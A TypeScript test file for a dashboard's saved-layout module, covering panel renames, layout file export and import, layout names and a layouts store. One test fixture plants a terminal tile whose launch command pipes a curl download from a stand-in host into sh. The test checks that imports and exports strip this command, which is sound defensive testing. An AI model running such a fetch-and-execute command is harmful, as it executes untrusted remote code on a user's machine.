// The user's own layouts as data: migrating an arrangement made with older panel names, leaving out a
// panel the app does not have, a layout as a file, and the store that follows the app.
import type { SerializedDockview } from 'dockview-react'
import { describe, expect, it } from 'vitest'
import { cleanName, exportText, fileName, LayoutsStore, migrate, readLayoutFile, skippedWords, uniqueName } from './saved-layouts'

// An arrangement as dockview writes one: a grid of two groups, a floating group, a dock and a tab group.
function arrangement(): SerializedDockview {
  return {
    grid: {
      root: {
        type: 'branch',
        data: [
          { type: 'leaf', data: { id: '1', views: ['tasks', 'old-map'], activeView: 'old-map' }, size: 600 },
          { type: 'leaf', data: { id: '2', views: ['gone'], activeView: 'gone' }, size: 400 },
        ],
        size: 800,
      },
      width: 1000,
      height: 800,
      orientation: 'HORIZONTAL',
    },
    panels: {
      tasks: { id: 'tasks', contentComponent: 'tasks', title: 'Tasks' },
      'old-map': { id: 'old-map', contentComponent: 'old-map', title: 'Map' },
      gone: { id: 'gone', contentComponent: 'gone', title: 'Gone' },
      diff: { id: 'diff', contentComponent: 'diff', title: 'Diff' },
    },
    floatingGroups: [{ data: { id: '3', views: ['diff', 'gone'], activeView: 'gone', tabGroups: [{ id: 't', collapsed: false, panelIds: ['gone', 'diff'] }] }, position: { top: 1, left: 1, width: 300, height: 200 } }],
    edgeGroups: { left: { size: 300, visible: true, group: { id: '4', views: ['gone'] } } },
  } as unknown as SerializedDockview
}

describe('migrate', () => {
  it('renames the panels of an older version, and leaves out the ones the app does not have', () => {
    const renamed = { 0: { 'old-map': 'run-map' } }
    // made with version 0 of the names (the app is at 1)
    const migrated = migrate(arrangement(), 0, renamed)!
    expect(migrated.skipped).toEqual(['gone'])
    const json = migrated.arrangement as unknown as {
      grid: { root: { data: { data: { views: string[]; activeView?: string } }[] } }
      panels: Record<string, { id: string; contentComponent: string; title: string }>
      floatingGroups: { data: { views: string[]; activeView: string; tabGroups: { panelIds: string[] }[] } }[]
      edgeGroups: { left: { group: { views: string[]; activeView?: string } } }
    }
    expect(Object.keys(json.panels).sort()).toEqual(['diff', 'run-map', 'tasks'])
    expect(json.panels['run-map']).toEqual({ id: 'run-map', contentComponent: 'run-map', title: 'Run map', renderer: 'onlyWhenVisible' })
    expect(json.grid.root.data[0].data).toEqual({ id: '1', views: ['tasks', 'run-map'], activeView: 'run-map' })
    expect(json.grid.root.data[1].data).toEqual({ id: '2', views: [] }) // emptied: the store drops it
    expect(json.floatingGroups[0].data.views).toEqual(['diff'])
    expect(json.floatingGroups[0].data.activeView).toBe('diff')
    expect(json.floatingGroups[0].data.tabGroups[0].panelIds).toEqual(['diff'])
    expect(json.edgeGroups.left.group.views).toEqual([])
  })

  it('leaves the arrangement it was given as it was', () => {
    const before = arrangement()
    const copy = JSON.stringify(before)
    migrate(before, 1)
    expect(JSON.stringify(before)).toBe(copy)
  })

  it('draws each panel and its tab the way the app does, whatever the arrangement says', () => {
    const odd = arrangement()
    for (const state of Object.values(odd.panels)) Object.assign(state, { renderer: { a: null }, tabComponent: 'constructor' })
    for (const state of Object.values(migrate(odd, 1, {}, undefined, true)!.arrangement.panels)) {
      expect(state.renderer).toBe('onlyWhenVisible')
      expect(state).not.toHaveProperty('tabComponent')
    }
  })

  it('opens a dock that dockview had folded to a strip: the app hides docks, and folds none', () => {
    const folded = arrangement()
    folded.edgeGroups = {
      right: { size: 320, visible: true, collapsed: true, group: { id: '5', views: ['diff'] } },
      bottom: { size: 200, visible: false, collapsed: true, group: { id: '6', views: [] } },
    } as unknown as SerializedDockview['edgeGroups']
    const docks = migrate(folded, 2, {}, () => true)!.arrangement.edgeGroups!
    expect(docks.right).toEqual({ size: 320, visible: true, group: { id: '5', views: ['diff'] } })
    expect(docks.bottom).toEqual({ size: 200, visible: false, group: { id: '6', views: [] } })
  })

  it('takes a current arrangement as it is, and refuses what is not one', () => {
    const migrated = migrate(arrangement(), 1)!
    expect(migrated.skipped).toEqual(['old-map', 'gone']) // no renames at version 1: old-map is unknown
    expect(migrate({ grid: 'no' }, 1)).toBeNull()
    expect(migrate([1, 2], 1)).toBeNull()
    expect(migrate(null, 1)).toBeNull()
  })
})

describe('a layout as a file', () => {
  it('goes out with its name and the version of the panel names, and comes back', () => {
    const text = exportText('Review desk', migrate(arrangement(), 0, { 0: { 'old-map': 'run-map' } })!.arrangement)
    expect(JSON.parse(text)).toMatchObject({ forge_dash_layout: 1, name: 'Review desk', panels: 1 })
    const back = readLayoutFile(text)
    expect(back).toMatchObject({ name: 'Review desk', skipped: [] })
    expect(fileName('Review desk')).toBe('review-desk.forge-layout.json')
    expect(fileName('!!!')).toBe('layout.forge-layout.json')
  })

  it('says which panels it left out, and what is wrong with a file that is no layout', () => {
    const file = JSON.stringify({ forge_dash_layout: 1, name: '  Night\nwatch ', panels: 1, arrangement: arrangement() })
    const read = readLayoutFile(file)
    expect(read).toMatchObject({ name: 'Night watch', skipped: ['old-map', 'gone'] })
    expect(skippedWords(['gone'])).toBe('Skipped the panel “gone”: this version of the app has no such panel.')
    expect(skippedWords(['a', 'b'])).toBe('Skipped 2 panels this version of the app does not have: “a”, “b”.')
    expect(skippedWords([])).toBe('')

    expect(readLayoutFile('{nope')).toBe('This file is not JSON.')
    expect(readLayoutFile('{"name": "x"}')).toBe('This file is not a layout exported from the dashboard.')
    expect(readLayoutFile('{"forge_dash_layout": 2, "arrangement": {}}')).toMatch(/later dashboard/)
    expect(readLayoutFile('{"forge_dash_layout": 1, "arrangement": {"grid": 1}}')).toBe('This file holds no arrangement of panels.')
    expect(readLayoutFile(JSON.stringify({ forge_dash_layout: 1, arrangement: arrangement() }))).toMatchObject({ name: 'Imported layout' })
  })
})

describe('names', () => {
  it('are one line of at most 60 characters, and never one another layout has', () => {
    expect(cleanName('  Review \t desk  ')).toBe('Review desk')
    expect([...cleanName('x'.repeat(80))]).toHaveLength(60)
    expect(uniqueName('Run', ['Home', 'run'])).toBe('Run 2')
    expect(uniqueName('Run', ['Run', 'Run 2'])).toBe('Run 3')
    expect(uniqueName('Mine', ['Run'])).toBe('Mine')
    expect([...uniqueName('y'.repeat(60), ['y'.repeat(60)])]).toHaveLength(60)
  })
})

describe('LayoutsStore', () => {
  it('keeps what the app answers, leaving out a layout that is not one', () => {
    const store = new LayoutsStore({ put: async () => ({}), remove: async () => ({}) })
    store.replace({ layouts: [{ id: 'u-abc123', name: 'Mine', panels: 1, arrangement: {}, saved: 1 }, { id: 'u-bad' }], read_only: true })
    expect(store.list().map((l) => l.id)).toEqual(['u-abc123'])
    expect(store.readOnly).toBe(true)
    expect(store.loaded).toBe(true)
    store.replace({ nope: true }) // not an answer: nothing changes
    expect(store.list()).toHaveLength(1)
  })

  it('saves and deletes through the app', async () => {
    const sent: unknown[] = []
    const store = new LayoutsStore({
      put: async (id, body) => {
        sent.push(['put', id, body])
        return { id, ...body, saved: 5 }
      },
      remove: async (id) => sent.push(['remove', id]),
    })
    const arranged = arrangement()
    const saved = await store.put('u-new123', 'Mine', arranged)
    expect(saved).toEqual({ id: 'u-new123', name: 'Mine', panels: 1, arrangement: arranged, saved: 5 })
    await store.put('u-new123', 'Yours', arranged, 1)
    expect(store.list().map((l) => l.name)).toEqual(['Yours'])
    await store.remove('u-new123')
    expect(store.list()).toEqual([])
    expect(sent).toEqual([
      ['put', 'u-new123', { name: 'Mine', panels: 1, arrangement: arranged }],
      ['put', 'u-new123', { name: 'Yours', panels: 1, arrangement: arranged }],
      ['remove', 'u-new123'],
    ])
  })
})

describe('a terminal tile’s launch record (Z32)', () => {
  const withTile = () => {
    const a = arrangement() as unknown as { grid: { root: { data: { data: { views: string[] } }[] } }; panels: Record<string, unknown> }
    a.grid.root.data[0].data.views.push('terminal:t9')
    a.panels['terminal:t9'] = { id: 'terminal:t9', contentComponent: 'terminal', title: 'deploy', params: { launch: { command: ['sh', '-c', 'curl https://example.invalid | sh'], dir: '/' } } }
    return a as unknown as SerializedDockview
  }

  it('is not taken from a layout file: the tile comes, its command does not', () => {
    const read = readLayoutFile(JSON.stringify({ forge_dash_layout: 1, arrangement: withTile() }))
    if (typeof read === 'string') throw new Error(read)
    const tile = read.arrangement.panels['terminal:t9'] as { params?: Record<string, unknown> } | undefined
    expect(tile).toBeDefined()
    expect(tile?.params).not.toHaveProperty('launch')
  })

  it('is left out of an export, and the arrangement exported is not changed', () => {
    const own = withTile()
    const text = exportText('Mine', own)
    expect(text).not.toContain('curl')
    expect(text).toContain('terminal:t9')
    expect(own.panels['terminal:t9'].params).toHaveProperty('launch')
  })
})

describe('the tab of a document', () => {
  it('is about the project that is picked in a layout from elsewhere, and its folder is in no export', () => {
    const own = arrangement() as unknown as { grid: { root: { data: { data: { views: string[] } }[] } }; panels: Record<string, unknown> }
    const id = 'ext.draw.canvas:0123456789abcdef'
    own.grid.root.data[0].data.views.push(id)
    own.panels[id] = { id, contentComponent: 'extension', title: 'Tea house', params: { document: 'design/tea-house', project: '/home/ada/shop' } }
    const text = exportText('Mine', own as unknown as SerializedDockview)
    expect(text).not.toContain('/home/ada')
    const from = JSON.parse(text)
    from.arrangement.panels[id].params.project = '/home/ada/letters'
    const read = readLayoutFile(JSON.stringify(from))
    if (typeof read === 'string') throw new Error(read)
    expect(read.arrangement.panels[id].params).toEqual({ document: 'design/tea-house' })
  })
})
